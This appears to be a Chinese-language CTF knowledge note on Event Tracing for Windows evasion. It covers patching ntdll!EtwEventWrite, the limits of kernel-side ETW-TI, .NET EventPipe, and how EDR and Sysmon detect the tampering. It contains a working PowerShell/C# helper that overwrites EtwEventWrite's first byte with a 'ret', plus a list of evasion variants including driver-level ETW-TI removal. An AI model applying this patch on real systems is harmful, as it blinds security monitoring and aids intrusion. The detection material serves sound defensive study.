---
title: "CTF Misc - ETW 与 ETW-TI 补丁对抗"
categories: ["misc"]
topics:
  - "ETW 用户态写入路径"
  - "EtwEventWrite stub 补丁"
  - "ETW-TI 内核 provider"
  - "provider GUID 与消费者分工"
  - "遥测缺口与自洽性校验"
  - "EventPipe 与 EventSource 通道"
signals:
  - 'ntdll!EtwEventWrite 的首字节为 0xC3，或为 0x33 0xC0'
  - 'logman query -ets 中看不到 Microsoft-Windows-Threat-Intelligence 会话'
  - 'logman start 以该 provider GUID 开会话时报 Access is denied'
  - '进程存在 PowerShell 执行痕迹，但 4104 与 4688 同时为空'
  - 'dotnet-trace 能抓到该进程的 runtime 事件，而 .etl 里对应时间段为空'
  - 'EDR agent 内有周期性读取 ntdll 代码段的线程（线程起始地址不在模块内）'
  - 'Sysmon 事件 1/3 正常，而该进程的 .NET/脚本事件为零'
load_when: "载荷需要压掉日志、或发现 EDR 依赖 ETW-TI 遥测时，判断 patch 位是否可行、哪些通道根本关不掉、以及关掉后会在哪一层被反查时加载"
---

# CTF Misc - ETW 与 ETW-TI 补丁对抗

> **适用版本**：Windows 10 22H2（19045）、Windows 11 23H2/24H2（22631/26100）；ETW 自 Vista 起稳定，ETW-TI 自 Windows 10 1809（17763）引入并由 Defender/EDR 消费；.NET 6/8 的 EventPipe 与 `dotnet-trace` 在 Win10 1809+ 可用。
> **最后更新**：2026-12-13
> **覆盖**：用户态写入路径（`EventWrite`→`EtwEventWrite`→`NtTraceEvent`）、关键 provider GUID 与消费者分工、`EtwEventWrite` 单字节补丁为何只压掉一半遥测、ETW-TI 为何必须内核侧才能关、.NET 的 ETW/EventPipe 双通道、自洽性校验与 Sysmon/EDR 反查手段。
> **参考**：Microsoft Learn ETW 与 EventProvider 文档、repnz 的 provider manifest 仓库、xpnsec 的 .NET ETW 研究、Sysmon 与 PerfView 官方文档。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

ETW 对抗的关键判断只有一句：**这条遥测是谁写的**。写在自己进程里的 provider 可以被 patch 掉，写在内核里的（ETW-TI、Kernel-Process、Sysmon 的进程/网络事件）不行。

| 观察点 | 含义 | 下一步 |
|---|---|---|
| `ntdll!EtwEventWrite` 首字节为 `C3` | 已被改成"直接返回 0"，本进程 ETW 静默 | 与磁盘副本 diff，见 Step 3 |
| `logman query -ets` 无 `Threat-Intelligence` 会话 | ETW-TI 没开，不等于能关 | 用 Step 2 试开会话拿 `0x5` |
| `logman start ... -ets` 报 `Access is denied` | 会话被系统保护或权限不足 | 放弃会话层，转 provider 层 |
| 有 PowerShell 执行痕迹但 4104/4688 全空 | 通道被停或遥测被摘 | `wevtutil gl` 看 `enabled` 与 `retention` |
| 该进程 `.etl` 为空、`dotnet-trace` 有数据 | 只断了 ETW 一路，EventPipe 仍在 | 说明 patch 有覆盖盲区 |
| `Get-WinEvent -LogName 'Microsoft-Windows-Kernel-Process'` 仍有事件 | 内核 provider 未受影响 | 别指望 patch 压掉进程创建 |
| Sysmon 3/22 正常而 1 缺失 | 输出被定向到了非默认通道 | 检查 `sysmon -c` 配置 |
| EDR 进程存在读取 ntdll 代码段的周期线程 | 有完整性自检 | 预期 patch 会在数秒内被反查 |
| `EtwEventWrite` 前导不是 `4C 8B DC`/`48 83 EC 28` | 已被 inline hook 或 patch | 读完整 16 字节再判 |
| `EtwEventWriteFull` 仍可正常返回 | 只补了一个导出，其他导出照写 | 枚举全部 `Etw*` 导出 |

这里有个常见误解需要先破掉：**"打了 ETW 补丁 = 没有日志"**。Sysmon 的 1/3/7/8/10/11/22 来自内核 provider，`Microsoft-Windows-Kernel-Process` 也是内核写的；用户态 `ret` 只让**本进程主动上报**的那部分消失，覆盖面比想象中小得多。

## 核心知识点

### 用户态写入路径：从 EventWrite 到 NtTraceEvent

provider 先用 `EventRegister(&ProviderGuid, EnableCallback, ctx, &RegHandle)` 注册，拿到 `REGHANDLE`；随后每次写事件调 `EventWrite(RegHandle, &eventDescriptor, count, dataDescriptors)`。`advapi32!EventWrite` 只是一层转发，真正的实现是 `ntdll!EtwEventWrite`，它再调 `NtTraceEvent` 进内核。

两个结构体的布局决定了"能不能造出合法事件"，也是自己做 ETW 消费时的必备知识：

| 结构 | 大小 | 字段偏移 |
|---|---|---|
| `EVENT_DESCRIPTOR` | 16 字节 | `Id`@0（USHORT）、`Version`@2、`Channel`@3、`Level`@4、`Opcode`@5、`Task`@6（USHORT）、`Keyword`@8（ULONGLONG） |
| `EVENT_DATA_DESCRIPTOR` | 16 字节 | `Ptr`@0（ULONGLONG）、`Size`@8（ULONG）、`Reserved`@12 |

`ntdll` 里同名/近名导出一共有五个，都值得单独看：`EtwEventWrite`、`EtwEventWriteFull`、`EtwEventWriteEx`、`EtwEventWriteString`、`EtwEventWriteTransfer`。它们共享同一个 `NtTraceEvent` 尾段，但入口各自独立——**只 patch 一个，其余四个照常工作**，这是"补丁打了但日志还在"的第一大来源。

x64 上这些 stub 的典型前导是 `4C 8B DC`（`mov r11, rsp`）后接 `48 83 EC 28`，函数体约 `0x30` 字节；一旦首字节变成 `C3` 或 `33 C0`，说明入口已被改写。

### 关键 provider、GUID 与消费者分工

| Provider | GUID | 写入方 | 能否被用户态 patch 影响 |
|---|---|---|---|
| `Microsoft-Windows-Threat-Intelligence` | `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}` | 内核 | 否，只能内核侧或 PPL 侧处理 |
| `Microsoft-Windows-Kernel-Process` | `{22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}` | 内核 | 否 |
| `Microsoft-Windows-Sysmon` | `{5770385F-C22A-43E0-BF4C-06F5698FFBD9}` | Sysmon 驱动 | 否（配置本身可改） |
| `Microsoft-Windows-DotNETRuntime` | `{E13C0D23-CCBC-4E12-B931-02C38BC9D2B7}` | 进程内 coreclr | 是 |
| `Microsoft-Windows-PowerShell` | `{A0C1853B-5C40-4B15-8766-3CF1C58F985A}` | 进程内宿主 | 是（4104 即由此落盘） |

分工决定了 patch 的收益：把 `EtwEventWrite` 改成 `ret`，等于关掉"本进程自己上报"的所有事件，包括 .NET 的 JIT/AssemblyLoader、PowerShell 的脚本块、部分 AMSI provider 的内部事件，甚至 EDR 自己注入到本进程的用户态遥测钩子。但进程创建、线程创建、映像加载、网络连接这些由内核发起的事件一条都不会少。

### 单字节补丁为什么有效、又为什么短命

机制很直接：`EtwEventWrite` 的返回值类型是 `ULONG`（Win32 错误码），调用方普遍只判 `0`。把入口首字节改成 `C3`，函数立即返回，`EAX` 里的残留值恰好通常是 0，于是调用方认为"写成功"，事件却从未离开进程。这比返回错误码更隐蔽——返回错误会让 provider 打日志或重试。

它的短命同样直接：

| 失效层 | 谁在查 | 判据 |
|---|---|---|
| 字节完整性 | EDR 自检线程 | 周期性 `memcmp` 磁盘副本与内存首 16 字节，差异即告警 |
| 页属性 | EDR/内核回调 | `.text` 出现 `PAGE_EXECUTE_READWRITE` 或 `MEM_PRIVATE` 改写痕迹 |
| 语义自洽 | 检测规则 | provider 已被 `EventRegister` 使能（enable callback 收到 `TRUE`）却零事件 |
| 调用方校验 | 部分 EDR | 自己用 `EtwEventWrite` 写心跳事件，缺失即判定被 patch |

其中"语义自洽"最难绕：enable callback 是在注册时由内核回调的，patch 入口不影响注册状态，于是"已使能 + 无事件"在消费端就是一个显眼的空洞。

### ETW-TI 为何用户态关不掉

ETW-TI 的事件由内核在 `NtAllocateVirtualMemory`、`NtProtectVirtualMemory`、`NtMapViewOfSection`、`NtQueueApcThread`、`NtSetContextThread`、`NtReadVirtualMemory`、`NtWriteVirtualMemory` 等系统调用内部直接 `EtwWrite`，与调用方进程的 `ntdll` 状态无关。

消费侧的门槛更高：会话必须以 system logger 方式启用，且消费者进程要是 PPL 反恶意软件签名级别（`PsProtectedSignerAntimalware`）。普通管理员进程调用 `EnableTraceEx2` 会拿到 `ERROR_ACCESS_DENIED`（5）；用 `logman` 起同名会话也一样被拒。事件号从 1 开始排列：

| 事件号 | 语义 | 关键字段 |
|---|---|---|
| 1 | `TASK_ALLOCVM` | `CallingProcessId`、`BaseAddress`、`RegionSize`、`ProtectionMask` |
| 2 | `TASK_PROTECTVM` | 同上，另有 `OldProtectionMask` |
| 3 | `TASK_MAPVIEW` | `SectionObject`、`ViewBase` |
| 4 | `TASK_QUEUEUSERAPC` | `TargetProcessId`、`ApcRoutine` |
| 5 | `TASK_SETTHREADCONTEXT` | `TargetThreadId`、`ContextFlags` |
| 6 / 7 | `TASK_READVM` / `TASK_WRITEVM` | `BaseAddress`、`RegionSize` |

8–14 是同序的远端变体（`_REMOTE`：AllocVM/ProtectVM/MapView/QueueApc/SetContext/ReadVM/WriteVM），15 之后随 build 增补线程与设备 IO 类事件。消费端应当按 `Task` 名而不是硬编码事件号分类，否则换 build 就会错位。事件里可选携带 `CallStack`，这正是"调用栈上没有 ntdll 帧"被判定的数据来源。

### .NET 的双通道：ETW 与 EventPipe

`EventSource` 在 Windows 上不是只有 ETW 一条路。`Microsoft-Windows-DotNETRuntime` 走 ETW，`EventPipe` 走进程内的 ring buffer，由 `dotnet-trace`/`dotnet-counters`/`dotnet-monitor` 通过诊断端口读取。两者是独立的写入路径：

- patch `EtwEventWrite` 之后，`.etl` 里 runtime 事件消失，但 `dotnet-trace collect -p <pid>` 仍能拿到 JIT、AssemblyLoader、Exception 事件。
- `EventPipe` 默认不开会话，只有在 consumer attach 时才写；这意味着 CTF 里"本地能抓到、远端抓不到"很常见。
- `DiagnosticSource` 是纯托管观察者模型，不发 ETW 也不发 EventPipe，进程外完全看不到。

所以"用 .NET 载荷 + 关 ETW"并不等于隐身：`EventPipe` 需要显式 attach，而 EDR 恰恰会对自己感兴趣的高风险进程做 attach。

### 自洽性校验与检测侧

检测 ETW 篡改有三条成熟路线，实战里通常同时上：

- **完整性**：EDR 在启动时保存 `ntdll` `.text` 的哈希，之后按秒级周期重算；也有实现直接比对 16 字节前导。这条最容易被"改回去"绕过，所以配合随机采样。
- **语义**：provider 的 enable callback 状态与事件到达率做比值；`Microsoft-Windows-PowerShell` 会话使能却连续无 4104，直接进可疑队列。
- **旁路**：Sysmon 与 `Kernel-Process` 的内核事件独立于用户态，拿它们对齐时间线即可发现"进程做了事但没上报"的空洞。

Windows 事件侧可查的是 `Microsoft-Windows-PowerShell/Operational`（4104/4103/400/403）、`Windows PowerShell`（800）、`Microsoft-Windows-Windows Defender/Operational`（1116/1117）。Sysmon 侧 1/3/7/8/10/11/22/25 全部来自内核或驱动，是 patch 之后仍然可靠的对照源。

## 攻击链与解题流程

### Step 1 摸清当前 ETW 面：会话、provider、通道状态

**目的**：确认哪些会话在跑、哪些 provider 被使能、日志通道是否开启，形成"能关/不能关"的清单。

**命令**：

```powershell
logman query -ets
logman query providers | Select-String -Pattern 'Threat-Intelligence|DotNETRuntime|PowerShell|Kernel-Process|Sysmon'
wevtutil gl Microsoft-Windows-PowerShell/Operational
Get-WinEvent -ListLog *PowerShell* | Select-Object LogName, IsEnabled, RecordCount
```

**失败分支**：`logman query -ets` 报 `Error: Access is denied`，说明当前不是管理员，改用 `wevtutil gl` 与 `Get-WinEvent` 判断通道状态，并把"会话列表未知"记进结论；若 `logman query providers` 输出为空，可能是 `logman` 被裁或 PATH 异常，用完整路径 `%SystemRoot%\System32\logman.exe` 重试。

### Step 2 确认 ETW-TI 的真实边界

**目的**：证明 ETW-TI 不是"没开所以能关"，而是"开了也轮不到你关"，避免在错误方向上耗时。

**命令**：

```powershell
# 期望失败：普通管理员进程无法以 system logger 方式启用该 provider
logman start ti_probe -p '{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}' -o .\ti.etl -ets
logman stop ti_probe -ets
# 对照：同一个命令对用户态 provider 应当成功
logman start ps_probe -p '{A0C1853B-5C40-4B15-8766-3CF1C58F985A}' -o .\ps.etl -ets
logman stop ps_probe -ets
```

**失败分支**：第一条报 `Access is denied`（0x5）或 `The parameter is incorrect`，是预期结果，直接进入内核侧结论；若竟然成功，说明该机器上 ETW-TI 的 PPL 约束被放宽（例如测试签名或已装脆弱驱动），此时把"ETW-TI 可关"写进结论并转 Step 4。第二条若也失败，多半是权限问题而非 provider 问题，换管理员会话重试。

### Step 3 校验 stub 完整性：先看有没有被别人动过

**目的**：在 patch 之前记录基线，避免把 EDR 已有的 inline hook 误判成自己的补丁，也避免覆盖别人的改动。

**命令**：

```powershell
# 依赖「工具与脚本模板」里的 EtwAudit.ps1（定义 [W.Etw]）
. .\EtwAudit.ps1
[W.Etw]::Hex('ntdll.dll','EtwEventWrite',16)
[W.Etw]::Hex('ntdll.dll','EtwEventWriteFull',16)
[W.Etw]::Verdict('ntdll.dll','EtwEventWrite')
(Get-Item "$env:SystemRoot\System32\ntdll.dll").VersionInfo.FileVersion
```

**失败分支**：`GetProcAddress` 返回 0，说明导出名不匹配（32 位进程里 `EtwEventWrite` 在 `SysWOW64\ntdll.dll`，需换位数）；`Verdict` 输出 `HOOKED`（首字节 `E9`）时不要覆盖，先记录目标地址再决定是绕过还是放弃；若 PowerShell 本身已处于被 hook 状态，读取结果会失真，改用独立编译的小 exe 复核。

### Step 4 落地补丁并验证覆盖面

**目的**：用最小改动（单字节 `ret`）压掉本进程主动上报的 ETW，并实测哪些通道仍然存活。

**命令**：

```powershell
. .\EtwAudit.ps1
$old = [W.Etw]::SetByte('ntdll.dll','EtwEventWrite',0xC3)   # 返回原字节
"old=0x{0:X2}" -f $old
[W.Etw]::Verdict('ntdll.dll','EtwEventWrite')               # 期望 PATCHED
# 触发一次本进程 provider 写入（.NET 或 PowerShell 任意操作），再对比 .etl
[W.Etw]::Restore('ntdll.dll','EtwEventWrite')               # 用完立刻恢复
```

**失败分支**：`SetByte` 抛 `AccessViolationException`，说明页保护改不动（代码页只读且 `VirtualProtect` 被拦），改用 `NtProtectVirtualMemory` 或放弃；`Verdict` 仍为 `CLEAN` 说明写到了错误位数或错误的模块句柄（`GetModuleHandle("ntdll.dll")` 与进程实际加载的基址不一致）；`Restore` 失败会留下永久缺口，必须用 Step 3 的基线字节手工写回。

### Step 5 用双通道采集量化缺口

**目的**：给出"patch 前后各丢了哪些事件"的证据，而不是凭感觉宣称已静音。

**命令**：

```powershell
wpr -start GeneralProfile -filemode
# 此处执行一次目标操作（例如启动一个 .NET 程序并让它加载程序集）
Start-Sleep -Seconds 5
wpr -stop .\after.etl
tracerpt .\after.etl -o .\after.xml -of XML -y
(Select-String -Path .\after.xml -Pattern 'DotNETRuntime|PowerShell' -AllMatches).Count
dotnet-trace collect --process-id $PID --duration 00:00:05 --output .\after.nettrace
```

**失败分支**：`wpr` 报 `The specified profile was not found`，改用 `-start CPU` 或 `logman` 手工建会话；`tracerpt` 报 XML 过大，改用 `-of CSV` 后按列过滤；`dotnet-trace` 报 `Unable to connect to the DiagnosticPort`，说明诊断端口被 `DOTNET_EnableDiagnostics=0` 关闭——这本身就是"EventPipe 已被关"的结论，记下来即可。

## 常见变体与绕过

1. **patch `EtwEventWriteFull`** → 适用条件：目标 provider 走带 activity id 的写入路径；与主线差异：覆盖跨进程事件，但仍不触及内核 provider。
2. **patch `EtwEventWriteString`** → 适用条件：老式 `TraceEvent`/`EventLog` 风格写入；与主线差异：只压字符串型事件，4104 走的是 `EtwEventWrite`，不在此列。
3. **patch `NtTraceEvent`** → 适用条件：想一刀切所有 ETW 写入；与主线差异：它是 syscall stub，EDR 早已 hook，改动极易与安全产品互相踩踏，且会影响自身调用。
4. **IAT hook `advapi32!EventWrite`** → 适用条件：只针对本模块；与主线差异：模块私有，不影响同进程其他组件，隐蔽性更高但覆盖更窄。
5. **停 autologger 会话** → 适用条件：管理员且会话未被保护；与主线差异：只影响落盘，实时消费者仍在读。
6. **`EtwEventUnregister`** → 适用条件：能拿到自己的 `REGHANDLE`；与主线差异：只能注销自己注册的 provider，对宿主/EDR 无效。
7. **关日志通道（`wevtutil sl <log> /e:false`）** → 适用条件：管理员；与主线差异：事件照写，只是不落盘，取证时仍可从内存/转发端拿到。
8. **`.NET` 走 EventPipe 而非 ETW** → 适用条件：.NET 6/8 载荷；与主线差异：换的是通道不是权限，attach 的 consumer 仍能看到。
9. **驱动层摘 `EtwpDebuggerData` 或改 `EtwpTraceEvent`** → 适用条件：已有内核执行（BYOVD/漏洞驱动）；与主线差异：唯一能真正压掉 ETW-TI 的路径，代价是驱动加载事件 6/7045 与 CodeIntegrity 3004。
10. **对齐"消费端而不是写入端"** → 适用条件：能改 EDR 配置；与主线差异：不碰系统组件，改的是消费者订阅，留痕在配置变更而非内存。

## 工具与脚本模板

| 工具 | 版本区间 | 用途与关键参数 | 已知被杀/检测特征 |
|---|---|---|---|
| `logman` | 系统自带 | `query -ets`、`start <名> -p <GUID> -ets`、`stop` | 开会话需管理员，命令行留 4688 |
| `tracelog` | WDK 附带 | 内核级会话控制，`-guid`/`-f` | 驱动工具链，常被 EDR 关注 |
| `wevtutil` | 系统自带 | `gl`/`sl`/`qe` 读通道配置与导出 | 无 |
| `wpr`/`wpa` | ADK 10/11 | `-start GeneralProfile`、`-stop`、`tracerpt` 转换 | 需要管理员，`.etl` 落盘留 11 事件 |
| `PerfView` | 3.x | 图形化看 ETW provider 与栈 | 无 |
| `dotnet-trace` | 8.x/9.x | `collect -p <pid>` 走 EventPipe | 诊断端口连接会留进程内痕迹 |
| `dotnet-counters` | 8.x/9.x | 实时计数，验证 EventPipe 是否仍通 | 同上 |
| `System Informer` | 3.x | 查模块基址、线程起始地址、页属性 | 自身常被标记为工具 |
| `x64dbg` | 2023+ 构建 | 手工核对 `EtwEventWrite` 前导 | 调试器附加触发反调试 |
| `Sysmon` | 14.x/15.x | `-c` 加载配置，事件 1/3/7/8/10/22 | 配置缺失即盲区 |
| `pywintrace` | 0.9.x | Python 消费 ETW，做实时统计 | 需管理员会话 |
| `tracerpt` | 系统自带 | `-of XML/CSV` 统计事件条数 | 无 |

下面脚本只做"读 + 单字节写 + 恢复"，用于验证补丁位与判断既有 hook，不含任何载荷。

```powershell
# EtwAudit.ps1 —— I/O：控制台输出十六进制与判定；SetByte/Restore 需要同进程
Add-Type -Namespace W -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
public static class Etw {
  [DllImport("kernel32.dll", CharSet = CharSet.Unicode)]
  static extern IntPtr GetModuleHandle(string n);
  [DllImport("kernel32.dll", CharSet = CharSet.Ansi)]
  static extern IntPtr GetProcAddress(IntPtr h, string n);
  [DllImport("kernel32.dll")]
  static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint old);

  static Dictionary<string, byte> saved = new Dictionary<string, byte>();

  static IntPtr Addr(string mod, string fn) {
    IntPtr h = GetModuleHandle(mod);
    if (h == IntPtr.Zero) throw new ArgumentException("module not loaded: " + mod);
    IntPtr p = GetProcAddress(h, fn);
    if (p == IntPtr.Zero) throw new ArgumentException("export not found: " + fn);
    return p;
  }

  public static byte[] Bytes(string mod, string fn, int n) {
    var b = new byte[n];
    Marshal.Copy(Addr(mod, fn), b, 0, n);
    return b;
  }

  public static string Hex(string mod, string fn, int n) {
    return BitConverter.ToString(Bytes(mod, fn, n)).Replace("-", " ");
  }

  public static string Verdict(string mod, string fn) {
    var b = Bytes(mod, fn, 4);
    if (b[0] == 0xE9 || b[0] == 0xEB) return "HOOKED (jmp)";
    if (b[0] == 0xC3) return "PATCHED (ret)";
    if (b[0] == 0x33 && b[1] == 0xC0 && b[2] == 0xC3) return "PATCHED (xor eax,eax;ret)";
    if (b[0] == 0x4C && b[1] == 0x8B) return "CLEAN (prologue)";
    return "UNKNOWN";
  }

  public static byte SetByte(string mod, string fn, byte val) {
    IntPtr p = Addr(mod, fn);
    uint old;
    if (!VirtualProtect(p, (UIntPtr)1, 0x40, out old)) throw new InvalidOperationException("VirtualProtect failed");
    string key = mod + "!" + fn;
    if (!saved.ContainsKey(key)) saved[key] = Marshal.ReadByte(p);
    Marshal.WriteByte(p, val);
    VirtualProtect(p, (UIntPtr)1, old, out old);
    return saved[key];
  }

  public static void Restore(string mod, string fn) {
    string key = mod + "!" + fn;
    if (!saved.ContainsKey(key)) throw new InvalidOperationException("no saved byte for " + key);
    IntPtr p = Addr(mod, fn);
    uint old;
    VirtualProtect(p, (UIntPtr)1, 0x40, out old);
    Marshal.WriteByte(p, saved[key]);
    VirtualProtect(p, (UIntPtr)1, old, out old);
  }
}
'@
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
|---|---|---|
| 以为 patch 能压掉 Sysmon | 打了补丁，事件 1/3/22 照常出现 | `Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational'` 对比 patch 前后条数 |
| 只补 `EtwEventWrite` 一个导出 | 4104 消失但 .NET 事件还在 | `[W.Etw]::Hex` 检查 `EtwEventWriteFull`/`EtwEventWriteString` 是否仍为原始前导 |
| 把 `CLEAN` 判定当"没被 hook" | 有的 EDR 用 `push imm32; ret` 或 IAT 重定向 | 读 16 字节看 `0x68`/`FF 25`，并检查导入表项指向 |
| 返回值恒 0 被当成成功 | provider 不再报错，形成静默，反而可疑 | 在消费端统计"enable 了但零事件"的 provider |
| 在错误位数上 patch | 32 位进程读 64 位 `ntdll` 永远失败 | `[Environment]::Is64BitProcess` 与 `SysWOW64\ntdll.dll` |
| 补完忘记恢复 | EDR 自检在一次周期内发现 CRC 差异 | `[W.Etw]::Verdict` 复核，`Restore` 后重新读 |
| 认为 `.NET EventSource` 只有 ETW | patch 后 `dotnet-trace` 仍能抓到 JIT 事件 | `dotnet-trace collect --process-id $PID` |
| 用 `wevtutil` 关通道以为关掉了事件 | 事件仍在写，只是不落盘 | 用 `logman` 实时会话收一次，看是否仍有事件到达 |

## 进阶方向

1. 读 ETW 的 manifest 与 `EventRegister`/`EventWrite` 契约，手写一个最小 provider（注册 → 写一条事件 → 注销），理解 enable callback 与"已使能无事件"判据的因果关系。
2. 跟 ETW-TI 的消费端实现：研究 PPL 进程如何建 system logger 会话、`CallStack` 字段如何取到用户态帧，从而理解为什么"栈上没有 ntdll"是硬判据。
3. 研究 `EtwEventWrite` 与 `NtTraceEvent` 之间的 `EtwpEventWriteFull` 内部路径，找出除五个公开导出外还能被 patch 的中间点，以及它们各自的可见性。
4. 对比 .NET Framework 与 .NET 8 的 `EventSource` 落地实现（`eventpipe` vs `etw`），确认哪些事件只走一路，建立"通道矩阵"。

## 参考来源

- [Event Tracing for Windows (ETW) portal](https://learn.microsoft.com/en-us/windows/win32/etw/event-tracing-portal) （访问于 2026-12-13）
- [EventWrite function](https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventwrite) （访问于 2026-12-13）
- [EnableTraceEx2 function](https://learn.microsoft.com/en-us/windows/win32/api/evntrace/nf-evntrace-enabletraceex2) （访问于 2026-12-13）
- [Configuring and Starting an AutoLogger Session](https://learn.microsoft.com/en-us/windows/win32/etw/configuring-and-starting-an-autologger-session) （访问于 2026-12-13）
- [etw-providers-docs（provider manifest 与 GUID 汇总）](https://github.com/repnz/etw-providers-docs) （访问于 2026-12-13）
- [Hiding your .NET – ETW](https://blog.xpnsec.com/hiding-your-dotnet-etw/) （访问于 2026-12-13）
- [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-13）
- [PerfView](https://github.com/microsoft/perfview) （访问于 2026-12-13）
- [EventPipe](https://learn.microsoft.com/en-us/dotnet/core/diagnostics/eventpipe) （访问于 2026-12-13）
